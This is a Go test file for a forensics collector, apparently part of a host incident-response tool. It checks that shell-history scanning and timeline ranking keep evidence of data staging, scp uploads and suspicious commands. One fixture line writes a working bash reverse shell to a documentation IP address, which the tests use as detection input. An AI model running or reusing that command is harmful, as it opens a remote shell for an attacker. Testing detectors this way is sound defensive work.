package forensics

import (
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"guardian/collector/shared"
	"guardian/model"
)

func TestTrafficHistoryQuotaPreservesSuspiciousCommands(t *testing.T) {
	var history strings.Builder
	for i := range cmdHistMaxItems + 1 {
		fmt.Fprintf(&history, "scp /tmp/export-%d.zip backup@example.com:/archives/\n", i)
	}
	history.WriteString("bash -i >& /dev/tcp/192.0.2.1/1234 0>&1\n")
	path := filepath.Join(t.TempDir(), ".bash_history")
	if err := os.WriteFile(path, []byte(history.String()), 0600); err != nil {
		t.Fatal(err)
	}
	got := CollectCmdHistoryFrom([]string{path})
	if len(got) != trafficHistoryMaxItems+1 || !strings.Contains(got[0].Command, "bash -i") {
		t.Fatalf("got %d items; missing suspicious command or incorrect traffic cap", len(got))
	}
}

func TestTimelineCapRetainsStagingEvidenceWithoutDisplacingHighRisk(t *testing.T) {
	head := make([]model.FileTimelineItem, TimelineMaxItems)
	for i := range head {
		head[i] = model.FileTimelineItem{Path: fmt.Sprintf("/tmp/ordinary-%d.sh", i), RiskLevel: model.RiskHigh, RiskScore: 85}
	}
	for i := TimelineMaxItems - 2; i < TimelineMaxItems; i++ {
		head[i].RiskLevel, head[i].RiskScore = model.RiskMedium, 59
	}
	for i := range 3 {
		head = append(head, model.FileTimelineItem{Path: fmt.Sprintf("/tmp/staged-%d.zip", i), RiskLevel: model.RiskLow, RiskScore: 25})
	}
	got := RankAndCapTimeline(head, 7)
	if len(got) != TimelineMaxItems+1 || got[TimelineMaxItems-1].Path != "/tmp/staged-0.zip" || got[TimelineMaxItems].Path != "/tmp/staged-1.zip" {
		t.Fatalf("expected two staging slots within the timeline cap, got %d entries with tail %+v", len(got), got[len(got)-3:])
	}
	for _, entry := range got[1 : TimelineMaxItems-1] {
		if entry.RiskLevel != model.RiskHigh {
			t.Fatalf("a high-risk finding was displaced: %+v", entry)
		}
	}
}

func TestTrafficEvidenceSurvivesCollectorFilters(t *testing.T) {
	dir := t.TempDir()
	history := filepath.Join(dir, ".bash_history")
	if err := os.WriteFile(history, []byte("tar -czf /tmp/staged.tar.gz /srv/export\nscp /tmp/staged.tar.gz analyst@archive.example.net:/incoming/\necho scp\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	hits := CollectCmdHistoryFrom([]string{history})
	if len(hits) != 2 || hits[0].RiskReasons[0] != shared.StageCommandPrefix+"tar" || hits[1].RiskReasons[0] != shared.UploadCommandPrefix+"scp" {
		t.Fatalf("history evidence: %+v", hits)
	}
	webroot := filepath.Join(dir, "wwwroot")
	if err := os.Mkdir(webroot, 0o700); err != nil {
		t.Fatal(err)
	}
	file := filepath.Join(webroot, "database.sql")
	if err := os.WriteFile(file, []byte("fixture"), 0o600); err != nil {
		t.Fatal(err)
	}
	stat, err := os.Stat(file)
	if err != nil {
		t.Fatal(err)
	}
	now := time.Now()
	item, ok := ScoreTimelineFile(file, stat, now, now.Add(-time.Hour), make(map[string]string))
	if !ok || item.RiskLevel == model.RiskHigh {
		t.Fatalf("staging evidence retention: %+v, %t", item, ok)
	}
}
